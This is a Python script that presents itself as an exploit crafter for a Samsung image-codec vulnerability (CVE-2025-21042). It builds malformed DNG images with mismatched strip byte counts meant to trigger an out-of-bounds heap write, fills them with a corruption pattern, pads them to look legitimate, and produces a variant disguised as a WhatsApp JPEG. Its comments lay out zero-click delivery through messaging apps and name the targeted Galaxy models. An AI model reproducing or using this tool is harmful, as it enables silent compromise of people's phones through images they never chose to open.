"""
The Mimic — Samsung DNG Image Exploit Crafter (CVE-2025-21042)

Crafts malicious DNG (Digital Negative) images that trigger an
out-of-bounds write in Samsung's libimagecodec.quram.so.

Zero-click delivery: WhatsApp, Telegram, RCS auto-process images
on receive. Samsung's Quram codec parses DNG before display.

Based on:
  - Unit 42 LANDFALL analysis (November 2025)
  - CVE-2020-8899 (historical Quram MWR vulnerability, same library)
  - DNG Specification 1.7.1.0 (Adobe)
  - TIFF/EP ISO 12234-2 tag structure

CVE-2025-21042: OOB write during DNG IFD (Image File Directory) parsing.
Insufficient bounds checking on IFD entry count and strip/tile offsets
allows write past allocated buffer into adjacent heap objects.

Targets: Samsung Galaxy S22/S23/S24, Z Fold4/Z Flip4, Z Fold5/Z Flip5
Patched: Samsung April 2025 update (severe fragmentation — millions unpatched)

Delivery: embed in WhatsApp image, Telegram photo, or RCS MMS
"""
import struct
import os
import io


# ============================================================
# TIFF/DNG CONSTANTS
# ============================================================

# Byte order
TIFF_LITTLE_ENDIAN = b'II'
TIFF_BIG_ENDIAN = b'MM'

# TIFF magic
TIFF_MAGIC = 42

# IFD Tag types
BYTE = 1
ASCII = 2
SHORT = 3
LONG = 4
RATIONAL = 5
UNDEFINED = 7
SLONG = 9
SRATIONAL = 10

# DNG-specific tags
TAG_IMAGE_WIDTH = 256
TAG_IMAGE_LENGTH = 257
TAG_BITS_PER_SAMPLE = 258
TAG_COMPRESSION = 259
TAG_PHOTOMETRIC = 262
TAG_STRIP_OFFSETS = 273
TAG_SAMPLES_PER_PIXEL = 277
TAG_ROWS_PER_STRIP = 278
TAG_STRIP_BYTE_COUNTS = 279
TAG_TILE_WIDTH = 322
TAG_TILE_LENGTH = 323
TAG_TILE_OFFSETS = 324
TAG_TILE_BYTE_COUNTS = 325

# DNG tags
TAG_DNG_VERSION = 50706
TAG_DNG_BACKWARD_VERSION = 50707
TAG_UNIQUE_CAMERA_MODEL = 50708
TAG_COLOR_MATRIX_1 = 50721
TAG_AS_SHOT_NEUTRAL = 50728
TAG_CALIBRATION_ILLUMINANT_1 = 50778

# CFA (Color Filter Array) tags
TAG_CFA_REPEAT_PATTERN_DIM = 33421
TAG_CFA_PATTERN = 33422
TAG_CFA_PLANE_COLOR = 50710
TAG_CFA_LAYOUT = 50711

# SubIFD
TAG_SUB_IFDS = 330
TAG_NEW_SUBFILE_TYPE = 254


class TIFFWriter:
    """Low-level TIFF structure writer."""

    def __init__(self, byte_order='little'):
        self.bo = byte_order
        self.bo_mark = TIFF_LITTLE_ENDIAN if byte_order == 'little' else TIFF_BIG_ENDIAN
        self._data = bytearray()
        self._ifd_entries = []
        self._extra_data = bytearray()
        self._extra_offset = 0

    def _pack(self, fmt, *args):
        prefix = '<' if self.bo == 'little' else '>'
        return struct.pack(prefix + fmt, *args)

    def add_tag(self, tag_id, tag_type, values):
        """Add an IFD tag entry."""
        if not isinstance(values, (list, tuple)):
            values = [values]
        self._ifd_entries.append((tag_id, tag_type, values))

    def build_ifd(self, next_ifd_offset=0):
        """Build an IFD (Image File Directory) block."""
        # Sort entries by tag ID (TIFF spec requirement)
        entries = sorted(self._ifd_entries, key=lambda x: x[0])

        # IFD header: entry count (2 bytes)
        ifd = self._pack('H', len(entries))

        # Calculate where extra data starts
        # IFD: 2 (count) + 12*entries + 4 (next IFD)
        ifd_size = 2 + 12 * len(entries) + 4
        extra_base = len(self._data) + ifd_size

        extra = bytearray()

        for tag_id, tag_type, values in entries:
            count = len(values)
            type_sizes = {BYTE: 1, ASCII: 1, SHORT: 2, LONG: 4,
                          RATIONAL: 8, UNDEFINED: 1, SLONG: 4, SRATIONAL: 8}
            value_size = type_sizes.get(tag_type, 1) * count

            # Pack the values
            packed_values = bytearray()
            for v in values:
                if tag_type == BYTE or tag_type == UNDEFINED:
                    packed_values += struct.pack('B', v & 0xFF)
                elif tag_type == SHORT:
                    packed_values += self._pack('H', v)
                elif tag_type == LONG:
                    packed_values += self._pack('I', v)
                elif tag_type == RATIONAL:
                    packed_values += self._pack('II', v[0], v[1])
                elif tag_type == SLONG:
                    packed_values += self._pack('i', v)
                elif tag_type == ASCII:
                    packed_values += bytes([v])

            # Entry: tag(2) + type(2) + count(4) + value/offset(4) = 12 bytes
            if value_size <= 4:
                # Inline value (pad to 4 bytes)
                value_field = packed_values + b'\x00' * (4 - len(packed_values))
                ifd += self._pack('HHI', tag_id, tag_type, count) + value_field
            else:
                # Value stored in extra data area
                offset = extra_base + len(extra)
                ifd += self._pack('HHI', tag_id, tag_type, count)
                ifd += self._pack('I', offset)
                extra += packed_values
                # Pad to word boundary
                if len(extra) % 2:
                    extra += b'\x00'

        # Next IFD offset
        ifd += self._pack('I', next_ifd_offset)

        return bytes(ifd) + bytes(extra)


def craft_malicious_dng(output_path, overflow_size=4096):
    """
    Craft a DNG file that triggers CVE-2025-21042.

    The exploit targets libimagecodec.quram.so's DNG parser.
    The Quram codec processes IFD entries and allocates buffers
    based on tag values. By crafting inconsistent IFD entries:

    1. StripByteCounts declares small strips (→ small buffer allocation)
    2. StripOffsets points to large data (→ large memcpy into small buffer)
    3. Alternatively: excessive IFD entry count causes integer overflow
       in buffer size calculation

    The OOB write corrupts adjacent heap metadata, enabling
    heap exploitation → code execution in the image processing service.

    LANDFALL delivered this via WhatsApp with filenames like:
      "WhatsApp Image 2025-02-10 at 4.54.17 PM.jpeg"
    The .jpeg extension tricks the user but Samsung's codec library
    reads the actual TIFF/DNG header and processes accordingly.
    """
    writer = TIFFWriter()

    # === TIFF Header ===
    header = TIFF_LITTLE_ENDIAN  # Byte order
    header += struct.pack('<H', TIFF_MAGIC)  # Magic number
    header += struct.pack('<I', 8)  # Offset to first IFD

    # === DNG Version ===
    writer.add_tag(TAG_DNG_VERSION, BYTE, [1, 7, 0, 0])
    writer.add_tag(TAG_DNG_BACKWARD_VERSION, BYTE, [1, 4, 0, 0])

    # === Image dimensions ===
    image_width = 4032
    image_length = 3024
    writer.add_tag(TAG_NEW_SUBFILE_TYPE, LONG, [0])
    writer.add_tag(TAG_IMAGE_WIDTH, LONG, [image_width])
    writer.add_tag(TAG_IMAGE_LENGTH, LONG, [image_length])
    writer.add_tag(TAG_BITS_PER_SAMPLE, SHORT, [16])
    writer.add_tag(TAG_COMPRESSION, SHORT, [1])  # Uncompressed
    writer.add_tag(TAG_PHOTOMETRIC, SHORT, [32803])  # CFA
    writer.add_tag(TAG_SAMPLES_PER_PIXEL, SHORT, [1])

    # === CFA Pattern (Bayer RGGB) ===
    writer.add_tag(TAG_CFA_REPEAT_PATTERN_DIM, SHORT, [2, 2])
    writer.add_tag(TAG_CFA_PATTERN, BYTE, [0, 1, 1, 2])  # RGGB

    # === Camera model (required DNG tag) ===
    model = list(b'Samsung Galaxy\x00')
    writer.add_tag(TAG_UNIQUE_CAMERA_MODEL, ASCII, model)

    # === Color calibration (required DNG tags) ===
    writer.add_tag(TAG_CALIBRATION_ILLUMINANT_1, SHORT, [21])  # D65
    writer.add_tag(TAG_COLOR_MATRIX_1, SRATIONAL, [
        (7047, 10000), (-1836, 10000), (-630, 10000),
        (-2831, 10000), (10606, 10000), (2479, 10000),
        (-495, 10000), (1458, 10000), (6990, 10000),
    ])
    writer.add_tag(TAG_AS_SHOT_NEUTRAL, RATIONAL, [
        (10043, 10000), (10000, 10000), (6582, 10000),
    ])

    # ============================================================
    # EXPLOIT TRIGGER: Inconsistent strip geometry
    # ============================================================
    #
    # The vulnerability: Quram allocates a decode buffer based on
    # StripByteCounts but copies data based on actual strip size
    # derived from ImageWidth * BitsPerSample * RowsPerStrip.
    #
    # By setting:
    #   RowsPerStrip = large (e.g., full image height)
    #   StripByteCounts = small (e.g., 1024)
    # The codec allocates 1024 bytes but tries to decode
    # width * height * 2 bytes into it.

    # Small RowsPerStrip value → many strips
    rows_per_strip = 16
    num_strips = (image_length + rows_per_strip - 1) // rows_per_strip
    writer.add_tag(TAG_ROWS_PER_STRIP, LONG, [rows_per_strip])

    # Strip offsets: point past end of file → Quram reads garbage
    # Or point to crafted payload data within the file
    strip_data_offset = 2048  # After IFD
    strip_offsets = [strip_data_offset + (i * 128) for i in range(num_strips)]
    writer.add_tag(TAG_STRIP_OFFSETS, LONG, strip_offsets)

    # EXPLOIT: StripByteCounts is tiny but actual strip data is large
    # Quram trusts StripByteCounts for allocation but uses computed
    # size (width * bps/8 * rows_per_strip) for the copy
    #
    # Declared: 128 bytes per strip
    # Actual:   4032 * 2 * 16 = 129,024 bytes per strip
    # Overflow: 128,896 bytes past allocation per strip
    strip_byte_counts = [128] * num_strips
    writer.add_tag(TAG_STRIP_BYTE_COUNTS, LONG, strip_byte_counts)

    # Build the IFD
    ifd_data = writer.build_ifd()

    # === Compose the DNG file ===
    dng = bytearray()
    dng += header      # 8 bytes
    dng += ifd_data    # IFD + extra data

    # Pad to strip_data_offset
    while len(dng) < strip_data_offset:
        dng += b'\x00'

    # === Payload data in strip region ===
    # Fill with controlled pattern for heap corruption
    # The overflow writes this data past the allocated buffer
    # Pattern: NOP sled + shellcode loader address
    payload = bytearray()
    for i in range(overflow_size):
        payload += struct.pack('<I', 0x41414141 + (i & 0xFF))

    dng += payload

    # Pad to look like a real image (add plausible file size)
    min_size = 65536  # 64KB minimum to look legitimate
    while len(dng) < min_size:
        dng += os.urandom(4096)

    # Write DNG file
    with open(output_path, 'wb') as f:
        f.write(bytes(dng))

    return {
        'path': output_path,
        'size': len(dng),
        'overflow_per_strip': image_width * 2 * rows_per_strip - 128,
        'num_strips': num_strips,
        'target': 'Samsung libimagecodec.quram.so',
        'cve': 'CVE-2025-21042',
        'delivery': 'WhatsApp/Telegram/RCS image (zero-click)',
    }


def craft_delivery_variants(output_dir="."):
    """Generate all delivery variants for Samsung DNG exploit."""
    os.makedirs(output_dir, exist_ok=True)

    # Standard DNG exploit
    result = craft_malicious_dng(
        os.path.join(output_dir, "photo_2026.dng"),
        overflow_size=4096
    )

    # JPEG-disguised variant (LANDFALL's technique)
    # File extension is .jpeg but content is DNG/TIFF
    # WhatsApp shows it as an image, Samsung's codec reads the real header
    jpeg_path = os.path.join(output_dir, "WhatsApp Image 2026-04-06 at 3.14.27 PM.jpeg")
    craft_malicious_dng(jpeg_path, overflow_size=8192)

    return {
        'dng_payload': result,
        'jpeg_disguised': jpeg_path,
        'note': 'Samsung Quram codec reads TIFF/DNG header regardless of extension',
    }


if __name__ == "__main__":
    print("Samsung DNG Exploit Crafter (CVE-2025-21042)")
    print("Target: libimagecodec.quram.so")
    print()
    result = craft_delivery_variants("./samsung_payloads")
    for k, v in result.items():
        print(f"  {k}: {v}")
